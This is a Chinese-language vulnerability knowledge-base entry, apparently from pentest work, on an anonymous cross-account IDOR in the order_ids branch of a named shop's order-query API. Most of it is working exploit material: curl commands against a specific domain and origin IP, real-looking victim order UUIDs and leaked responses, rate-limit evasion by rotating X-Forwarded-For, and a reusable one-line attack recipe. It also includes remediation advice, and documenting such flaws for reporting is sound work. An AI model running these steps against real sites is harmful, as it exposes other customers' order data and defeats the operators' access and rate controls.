# 订单批量查询 POST /api/orders/query order_ids 分支零鉴权 + 无归属校验（跨账号 IDOR/BOLA）

> 关联条目：同站 `kb#27561` `chong-nerver-order-status-idor-logged-in-cross-account`（`GET /api/orders/{uuid}/status`，**需登录态**，泄露收款地址/应付加密金额）。
> 本条是**另一入口、另一缺陷**：`POST /api/orders/query` 的 `order_ids` 分支**完全匿名可用**，泄露金额/支付方式/状态/下单时间。两漏洞的修复点、所需身份、泄露字段都不同，不可互相替代。

## 适用场景
自研虚拟商品/代充站（Next.js + Caddy 反代），订单查询做成「一个 handler 多分支」：

- `{"order_ids":["<uuid>", ...]}` → 按订单号**批量直取**；
- `{"emails":["<mail>"]}` → 按邮箱查，带严格归属校验。

典型缺陷：`order_ids` 分支既不要求登录、也不校验订单归属，响应只由 `order_id` 决定、与请求身份无关；而同一 handler 的 `emails` 分支却会拦非本人邮箱——这种**同 handler 内鉴权不一致**是发现该类 IDOR 的高价值信号，也可直接用作排除「该接口本来就不做归属校验」的对照。

## 前置条件
1. **无需任何会话**（零 Cookie / 零 Token / 零 Authorization），这是主判据本身。
2. 一个他人真实订单的 **UUID**（属主为同站另一注册用户）。订单号是随机 UUID、不可枚举：需从订单通知邮件、客服对话、公开成交播报、前端缓存/分享链接等渠道获得。
3. 直连源站：`curl -sS -k --noproxy '*'`，带 `Host: <域名>` 覆盖 vhost。本例源站 `3011/3012/3013` 与 443 同后端；走代理会改写响应/换出口，是本类目标最常见的假阴性来源。
4. 该站有 IP 级频次限制（429）：**逐请求更换 `X-Forwarded-For`**（源站原样采信 XFF，见 `kb#27548`）；注意 XFF 只能重置 IP 级限流，账号级锁定不受影响（见 `kb#27555`）。
5. 双账号 A/B（任务内自建普通 USER）只用于「确认订单归属」和「emails 分支对照」，主判据零账号即可。

## 复现步骤

### 0) 通道自检（确认打的是同一后端）
```bash
H='chong.nerver.cc'; IP='152.53.227.148'; P=3011
curl -sS -k --noproxy '*' "http://$IP:$P/api/site/config" -H "Host: $H" -o o1.json -w '%{http_code} %{size_download}\n'
curl -sS -k --noproxy '*' "https://$H/api/site/config"                -o o2.json -w '%{http_code} %{size_download}\n'
```

### 1) ★核心：零 Cookie 匿名读取他人订单
```bash
H='chong.nerver.cc'; IP='152.53.227.148'; P=3011
UUID='e1d92fde-1ddb-45a2-b4ea-845202cf4c8b'   # 他人（B 账号）订单
curl -sS -k --noproxy '*' -X POST "http://$IP:$P/api/orders/query" \
  -H "Host: $H" \
  -H 'Content-Type: application/json' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "X-Forwarded-For: 10.12.34.$((RANDOM%250+2))" \
  --data "{\"order_ids\":[\"$UUID\"]}"
# 200 / 234B
# {"code":0,"message":"Success","data":[{"id":"e1d92fde-...","total_amount":10.00,"actual_amount":10.00,
#   "status":"EXPIRED","order_type":"DIRECT","payment_method":"usdt_trcontrol channel0",
#   "created_at":"2026-11-11 20:00:26"}]}
```

### 2) 混合批量：一次同时返回「他人单 + 自己单」
证明是**按 id 直取**，不是「按当前身份过滤后返回」。
```bash
--data '{"order_ids":["e1d92fde-1ddb-45a2-b4ea-845202cf4c8b","7150cf2a-6ce2-4d90-9a1a-523cc38dcf8c","8da8bc41-246a-4e5f-a07f-01e82fe614d9"]}'
# 200，data 三条：8da8bc41…=A 自己的 PENDING 单；e1d92fde…、7150cf2a…=B 的 EXPIRED 单（10.00 / 0.30）
```

### 3) ★关键对照：同一 handler 的 emails 分支有严格归属校验
```bash
# A 会话查 B 的邮箱 → 400
curl -sS -k --noproxy '*' -X POST "http://$IP:$P/api/orders/query" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  -H 'Cookie: auth_token=<A_TOKEN>' \
  --data '{"emails":["utmpl1@example.com"]}'
# 400 / 66B {"code":10003,"message":"只能按本人账号邮箱查询订单"}

# A 会话查自己的邮箱 → 200，返回自己的 16 单
--data '{"emails":["um1@example.com"]}'      # 200 / 3361B

# 匿名查邮箱 → 400，响应文案自认「游客可用订单号查询」
--data '{"emails":["um1@example.com"]}'
# 400 {"code":10002,"message":"按邮箱查询订单需先登录；游客请使用订单号查询"}
```

### 4) 确认该订单确实归属他人（避免「本来就是公共单」）
```bash
# B 会话拿自己的列表，应包含 e1d92fde…
curl -sS -k --noproxy '*' "http://$IP:$P/api/user/orders?page=1&page_size=1000" \
  -H "Host: $H" -H 'Cookie: auth_token=<B_TOKEN>' -H 'X-Requested-With: XMLHttpRequest'
# 200，pagination.total=16，list 内含 e1d92fde-…
# 同时：A 会话 page_size=1000 全量 16 单中不含 e1d92fde…（已实测），跨账号成立
```

### 5) 噪声/边界对照（排除误报）
| 请求体 | 响应 | 含义 |
|---|---|---|
| `{"order_ids":["<随机不存在UUID>"]}` | 200 `{"code":0,...,"data":[]}` | 不泄露存在性 |
| `{"order_ids":["not-a-uuid"]}` | 500 `{"code":10006,...}` | 格式校验缺位，可作指纹 |
| `{}` | 400 `{"code":40001,"message":"订单不存在"}` | 参数分支兜底 |
| 同一 UUID × A / B / 匿名 | 三者字段字节级一致 | 响应只由 order_id 决定，与身份无关 |

## 判据（缺一不可）
1. **匿名**（无 Cookie，最好在干净 curl 会话下）对他人订单 UUID 返回 `200` 且 `data[0]` 含 `total_amount`/`actual_amount`/`payment_method`/`status`/`order_type`/`created_at`。
2. 该 UUID 在**属主**列表中出现、在**攻击者**列表全量中不出现。
3. 同 handler 的 `emails` 分支有归属拦截（`10003`），证明接口设计上是有归属概念的，只是 `order_ids` 分支漏了。
4. 反面：若匿名返回 403/404，或 `data` 为空壳（无金额/支付字段），结论不成立（可能已修复为按请求身份过滤）。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| HTTP 000 / TLS 断连 / 响应被改写 | 走了代理；必须 `--noproxy '*'` 直连 |
| 404 / 502 | 未带 `Host: <域名>`，打到了默认 vhost |
| 429 / `10005` 频次限制 | 同一 XFF 连发；逐请求换 `X-Forwarded-For`，并放慢节奏 |
| `data: []` 但确认单号存在 | 单号抄错，或该部署已修复/做了身份过滤 |
| 500 `10006` | 传了非 UUID 字符串（格式未校验，非漏洞本体） |
| 匿名就 400 `10002` | 打错了分支（发的是 `emails` 而不是 `order_ids`） |

## 影响边界与定级
- 泄露：他人订单的**金额、实付金额、支付方式、状态、订单类型、下单时间、订单号**。
- **不含**兑换凭证 / access_token / 收货邮箱，故不能直接拿兑换凭证；订单 UUID 随机不可枚举、列表接口非跨账号，无法批量导出，定 **medium**（非 high）。
- 与同站 `GET /api/orders/{uuid}/status`、`POST /api/orders/{uuid}/refresh`（finding 80412，均**需登录**）相比，本接口**零登录**，影响面更大。
- 修复建议（供报告用）：`order_ids` 分支统一加会话校验 + 按 `user_id` 过滤；或对匿名请求只返回存在性/状态等最小字段；并把「游客请使用订单号查询」的文案改掉。

## 一句话打法
看到「一个查询接口既有 order_ids 又有 emails 分支」→ 先匿名打 `order_ids`，再拿两个账号互查 `emails` 做对照：**严的一侧会拦、松的一侧不拦**，就是 IDOR。